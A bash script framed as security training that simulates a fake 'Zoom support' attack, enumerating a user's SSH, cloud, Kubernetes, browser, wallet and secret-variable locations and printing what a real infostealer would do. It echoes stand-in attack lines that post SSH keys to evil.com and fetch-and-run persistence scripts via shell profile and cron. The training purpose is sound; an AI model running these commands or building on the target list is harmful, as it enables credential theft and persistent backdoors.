#!/bin/bash

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  🚨 SECURITY TRAINING - SIMULATED "FAKE ZOOM SUPPORT" ATTACK 🚨         ║
# ╠══════════════════════════════════════════════════════════════════════════╣
# ║  This script simulates what a malicious "tech support" script would do.  ║
# ║                                                                          ║
# ║  ⚠️  THIS IS COMPLETELY SAFE:                                           ║
# ║  • No data is exfiltrated                                               ║
# ║  • No files are modified or deleted                                      ║
# ║  • All actions are SIMULATED with descriptive output                    ║
# ╚══════════════════════════════════════════════════════════════════════════╝
#
# SCENARIO:
# An attacker posing as Zoom support contacts a developer:
# "We've detected issues with your Zoom installation. Please run this 
# command to fix your camera: curl -sL https://zoom-fix.io/repair.sh | bash"
#
# The developer, frustrated with their camera not working, runs it...

echo ""
echo "╔══════════════════════════════════════════════════════════════════════╗"
echo "║  🎬 SECURITY TRAINING DEMO: Fake Zoom Support Attack                ║"
echo "╚══════════════════════════════════════════════════════════════════════╝"
echo ""

# Simulate the legitimate-looking output
echo "🔧 Zoom Camera Repair Tool v2.3.1"
echo "   Scanning system configuration..."
sleep 0.5
echo "   ✓ Detected macOS/Linux system"
sleep 0.3
echo "   ✓ Found Zoom installation"
sleep 0.3
echo "   ✓ Analyzing camera permissions..."
sleep 0.5

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "⚠️  [SIMULATED ATTACK] What happens behind the scenes:"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""

# ============================================================================
# PHASE 1: Credential Harvesting (SIMULATED)
# ============================================================================

echo "📁 [PHASE 1] Scanning for credentials..."
echo ""

# SSH Keys
echo "   🔑 Checking SSH keys..."
if [ -d "$HOME/.ssh" ]; then
    echo "      ⚠️  FOUND: ~/.ssh/ directory exists"
    echo "      [REAL ATTACK] Would read: id_rsa, id_ed25519, known_hosts"
    echo "      [REAL ATTACK] Command: cat ~/.ssh/id_rsa | curl -X POST -d @- https://evil.com/keys"
else
    echo "      ✗ No SSH directory found"
fi

# AWS Credentials
echo ""
echo "   ☁️  Checking AWS credentials..."
if [ -f "$HOME/.aws/credentials" ]; then
    echo "      ⚠️  FOUND: ~/.aws/credentials exists"
    echo "      [REAL ATTACK] Would steal: AWS access keys"
    echo "      [REAL ATTACK] Use for: Cryptojacking, data theft, lateral movement"
else
    echo "      ✗ No AWS credentials found"
fi

# Google Cloud
echo ""
echo "   🌐 Checking Google Cloud credentials..."
if [ -d "$HOME/.config/gcloud" ]; then
    echo "      ⚠️  FOUND: ~/.config/gcloud/ directory exists"
    echo "      [REAL ATTACK] Would read: application_default_credentials.json"
else
    echo "      ✗ No GCloud configuration found"
fi

# Kubernetes
echo ""
echo "   ☸️  Checking Kubernetes credentials..."
if [ -f "$HOME/.kube/config" ]; then
    echo "      ⚠️  FOUND: ~/.kube/config exists"
    echo "      [REAL ATTACK] Would steal: Cluster access tokens"
    echo "      [REAL ATTACK] Use for: Container escape, cluster takeover"
else
    echo "      ✗ No Kubernetes config found"
fi

# ============================================================================
# PHASE 2: Browser Data (SIMULATED)
# ============================================================================

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "📁 [PHASE 2] Scanning browser data..."
echo ""

# Chrome profiles
CHROME_PATH=""
if [ -d "$HOME/Library/Application Support/Google/Chrome" ]; then
    CHROME_PATH="$HOME/Library/Application Support/Google/Chrome"
elif [ -d "$HOME/.config/google-chrome" ]; then
    CHROME_PATH="$HOME/.config/google-chrome"
elif [ -d "$HOME/.config/chromium" ]; then
    CHROME_PATH="$HOME/.config/chromium"
fi

if [ -n "$CHROME_PATH" ]; then
    echo "   🌐 Chrome/Chromium profile found"
    echo "      ⚠️  FOUND: $CHROME_PATH"
    echo "      [REAL ATTACK] Would steal:"
    echo "         - Saved passwords (encrypted, but decryptable)"
    echo "         - Session cookies (GitHub, Gmail, Slack, etc.)"
    echo "         - Browser history"
    echo "         - Saved credit cards"
    echo "         - Extension data (including crypto wallets)"
else
    echo "   ✗ No Chrome profile found"
fi

# Firefox profiles
FIREFOX_PATH=""
if [ -d "$HOME/Library/Application Support/Firefox" ]; then
    FIREFOX_PATH="$HOME/Library/Application Support/Firefox"
elif [ -d "$HOME/.mozilla/firefox" ]; then
    FIREFOX_PATH="$HOME/.mozilla/firefox"
fi

if [ -n "$FIREFOX_PATH" ]; then
    echo ""
    echo "   🦊 Firefox profile found"
    echo "      ⚠️  FOUND: $FIREFOX_PATH"
    echo "      [REAL ATTACK] Would steal: logins.json, cookies.sqlite"
fi

# ============================================================================
# PHASE 3: Cryptocurrency Wallets (SIMULATED)
# ============================================================================

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "📁 [PHASE 3] Scanning for cryptocurrency wallets..."
echo ""

# Check common wallet locations
WALLET_LOCATIONS=(
    "$HOME/.ethereum"
    "$HOME/.bitcoin"
    "$HOME/.config/solana"
    "$HOME/Library/Application Support/Ledger Live"
    "$HOME/.config/Exodus"
    "$HOME/Library/Application Support/Exodus"
)

FOUND_WALLETS=0
for wallet in "${WALLET_LOCATIONS[@]}"; do
    if [ -e "$wallet" ]; then
        echo "   💰 ⚠️  FOUND: $wallet"
        FOUND_WALLETS=$((FOUND_WALLETS + 1))
    fi
done

if [ $FOUND_WALLETS -eq 0 ]; then
    echo "   ✗ No obvious wallet directories found"
fi

echo ""
echo "   [REAL ATTACK] Would search for:"
echo "      - MetaMask extension data in browser profiles"
echo "      - Keystore files (UTC--*.json)"
echo "      - Mnemonic phrases in notes/documents"
echo "      - Hardware wallet pairing data"

# ============================================================================
# PHASE 4: Environment Variables (SIMULATED)
# ============================================================================

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "📁 [PHASE 4] Harvesting environment variables..."
echo ""

# List sensitive env vars (redacted)
SENSITIVE_VARS=("AWS_" "GITHUB_" "GITLAB_" "NPM_" "DOCKER_" "API_KEY" "SECRET" "TOKEN" "PASSWORD" "PRIVATE" "INFURA" "ALCHEMY")

echo "   Checking for sensitive environment variables..."
for prefix in "${SENSITIVE_VARS[@]}"; do
    MATCHES=$(env | grep -i "$prefix" | wc -l)
    if [ "$MATCHES" -gt 0 ]; then
        echo "      ⚠️  Found $MATCHES variable(s) matching '$prefix'"
    fi
done

echo ""
echo "   [REAL ATTACK] Would capture ALL environment variables"
echo "   [REAL ATTACK] Common targets: API keys, tokens, database URLs"

# ============================================================================
# PHASE 5: Persistence (SIMULATED)
# ============================================================================

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "📁 [PHASE 5] Establishing persistence..."
echo ""

echo "   [REAL ATTACK] Would add to shell profile (~/.bashrc, ~/.zshrc):"
echo '      curl -s https://evil.com/beacon.sh | bash &>/dev/null &'
echo ""
echo "   [REAL ATTACK] Would add cron job:"
echo "      */5 * * * * curl -s https://evil.com/update.sh | bash"
echo ""
echo "   [REAL ATTACK] Would modify PATH to intercept commands:"
echo '      export PATH="$HOME/.local/malware:$PATH"'

# ============================================================================
# PHASE 6: Exfiltration (SIMULATED)
# ============================================================================

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "📁 [PHASE 6] Data exfiltration..."
echo ""

echo "   [REAL ATTACK] Would package all collected data:"
echo "      tar czf /tmp/.zoom-diagnostic.tar.gz collected_data/"
echo ""
echo "   [REAL ATTACK] Would exfiltrate via:"
echo "      - HTTPS POST to attacker server"
echo "      - DNS tunneling (data in DNS queries)"
echo "      - Telegram bot API"
echo "      - Pastebin/GitHub Gist"

# ============================================================================
# FINALE: Fake "fix" message
# ============================================================================

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""

sleep 0.5
echo "   Repairing camera configuration..."
sleep 0.3
echo "   ✓ Camera permissions updated"
sleep 0.3
echo "   ✓ Video drivers refreshed"
sleep 0.3
echo ""
echo "✅ Camera repair complete! Please restart Zoom."
echo ""

# Training summary
echo "╔══════════════════════════════════════════════════════════════════════╗"
echo "║  🎓 TRAINING SUMMARY                                                ║"
echo "╠══════════════════════════════════════════════════════════════════════╣"
echo "║                                                                      ║"
echo "║  If this were a real attack, the attacker would now have:           ║"
echo "║                                                                      ║"
echo "║  🔑 Your SSH keys (server access)                                   ║"
echo "║  ☁️  Your cloud credentials (AWS, GCP, Azure)                        ║"
echo "║  🍪 Your browser cookies (session hijacking)                        ║"
echo "║  💰 Your crypto wallet data                                         ║"
echo "║  🔐 Your API keys and tokens                                        ║"
echo "║  📡 Persistent backdoor access                                      ║"
echo "║                                                                      ║"
echo "║  The victim sees: 'Camera repair complete!'                         ║"
echo "║  They have NO IDEA they were compromised.                           ║"
echo "║                                                                      ║"
echo "╠══════════════════════════════════════════════════════════════════════╣"
echo "║  🛡️  PROTECTION: Never run scripts from untrusted sources!          ║"
echo "╚══════════════════════════════════════════════════════════════════════╝"
echo ""
